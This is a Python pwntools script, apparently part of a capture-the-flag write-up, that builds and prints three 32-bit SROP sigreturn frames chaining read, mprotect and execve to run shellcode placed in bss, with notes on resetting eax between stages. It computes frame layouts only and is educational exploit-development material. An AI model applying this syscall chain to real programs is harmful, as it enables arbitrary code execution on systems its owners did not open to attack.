#!/usr/bin/env python3
"""构造 SROP "系统调用链"的三段 sigcontext，打印字段与偏移（只算布局，不执行）。

背景：一个 sigcontext 只能恢复一次上下文，所以只能做一次系统调用。要连做几件事，
就得让"这一条 syscall 的落点"正好是"下一段 frame"。ctf-wiki 的 SROP 页把这种
做法叫 system call chains。`smallest` 一条 execve 就够，用不到链；这里用 32 位
的字段布局演示怎么把三段拼起来。

    python3 exp/srop_chain_frames.py
"""
from pwn import SigreturnFrame, constants, context

context.update(arch="i386", bits=32, os="linux", kernel="i386")

INT80 = 0x0804875F         # fuckup 里的 int 0x80
BSS = 0x0804CA60           # 一段可写、地址已知的落点

# 每段：要执行的系统调用号写进 eax；eip 指向 int 0x80；esp 指向下一段 frame
STAGES = [
    ("① read 第二阶段进 bss",
     dict(eax=constants.SYS_read, ebx=0, ecx=BSS, edx=0x100,
          esp=BSS + 0x100, eip=INT80)),
    ("② 把 bss 改成可执行",
     dict(eax=constants.SYS_mprotect, ebx=BSS & ~0xFFF, ecx=0x1000,
          edx=0x7, esp=BSS + 0x200, eip=INT80)),
    ("③ 执行 bss 上的 shellcode",
     dict(eax=constants.SYS_execve, ebx=BSS, ecx=0, edx=0,
          esp=BSS + 0x300, eip=INT80)),
]

CONT = [
    "接续方式：这段 syscall 必须能顺手把 eax 变回 119——",
    "  ① 用 read 的返回值（读到 119 字节），随后 `int 0x80; ret` 直接再进 sigreturn；",
    "  ② 或者让 eip 落在 pop eax … int 0x80 这类 gadget 上，由栈上的常量重设 eax=119。",
]


def main() -> None:
    print("链：read(0, bss, 0x100) → mprotect(bss, 0x1000, 7) → execve(bss)\n")
    for title, fields in STAGES:
        f = SigreturnFrame()
        for k, v in fields.items():
            setattr(f, k, v)
        raw = bytes(f)
        print(f"===== {title}（frame {len(raw)} 字节）")
        for k, v in fields.items():
            off = f._regs.index(k) * 4
            print(f"  {k:<4} = {v:#010x}    偏移 {off:#04x}")
        print()
    print("\n".join(CONT))
    print("\n注意：本脚本只做布局计算。要在本机真跑这条链，仍需要能执行 rt_sigreturn 的")
    print("内核；qemu/Rosetta 模拟层下这一步不可靠（见报告 1.3 节的环境说明）。")


if __name__ == "__main__":
    main()
